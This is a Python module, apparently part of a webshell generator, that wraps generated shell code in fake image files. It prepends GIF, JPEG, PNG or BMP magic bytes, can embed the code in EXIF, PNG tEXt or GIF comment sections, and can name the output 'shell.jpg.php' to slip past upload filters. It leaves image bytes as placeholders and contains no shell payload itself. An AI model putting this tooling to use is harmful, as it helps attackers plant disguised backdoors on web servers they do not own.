"""String-only image-ma (polyglot) skeleton composition.

No real image bytes are generated; brace placeholders such as
``{IMAGE_BYTES}`` remain in the output for the user to replace.
"""

from __future__ import annotations

from ..core.utils import escape_bytes
from .spec import WebshellSpec

IMAGE_EMBED_MODES = [
    ("end", "末尾附加（end）"),
    ("exif_comment", "JPEG EXIF Comment 位"),
    ("png_text", "PNG tEXt chunk"),
    ("gif_comment", "GIF 注释块"),
]

IMAGE_PREFIXES = [
    ("gif89a", "GIF89a", b"GIF89a"),
    ("jpeg", "JPEG 头部（\\xFF\\xD8\\xFF\\xE0）", b"\xff\xd8\xff\xe0"),
    ("png", "PNG 头部（\\x89PNG\\r\\n\\x1a\\n）", b"\x89PNG\r\n\x1a\n"),
    ("bmp", "BMP 头部（BM）", b"BM"),
    ("none", "无前缀", b""),
]


def image_prefix_label(prefix: bytes) -> str:
    raw = escape_bytes(prefix)
    return raw if raw else "无前缀"


def image_prefix_choices() -> list[tuple[str, str]]:
    return [(label, value) for value, label, _magic in IMAGE_PREFIXES]


def prefix_magic(prefix_id: str) -> bytes:
    for value, _label, magic in IMAGE_PREFIXES:
        if value == prefix_id:
            return magic
    return b""


def glue_image(spec: WebshellSpec, code: str) -> str:
    """Wrap a generated skeleton in a text-only image-ma skeleton."""
    magic = escape_bytes(spec.image_prefix) if spec.image_prefix else ""
    bytes_marker = "{IMAGE_BYTES}"
    if not spec.image_enabled:
        return code
    mode = spec.image_embed_mode
    if mode == "exif_comment":
        return (
            f"{magic}{bytes_marker}[JPEG EXIF Comment]\n{code}\n"
            "[/JPEG EXIF Comment]"
        )
    if mode == "png_text":
        return f"{magic}{bytes_marker}[PNG tEXt chunk]\n{code}\n[/PNG tEXt chunk]"
    if mode == "gif_comment":
        return f"{magic}{bytes_marker}[GIF comment]\n{code}\n[/GIF comment]"
    return f"{magic}{bytes_marker}{code}"


def output_filename(spec: WebshellSpec) -> str:
    ext = spec.image_output_ext.lstrip(".") or "jpg"
    base = f"shell.{ext}"
    if spec.image_double_ext:
        return base + ".php"
    return base
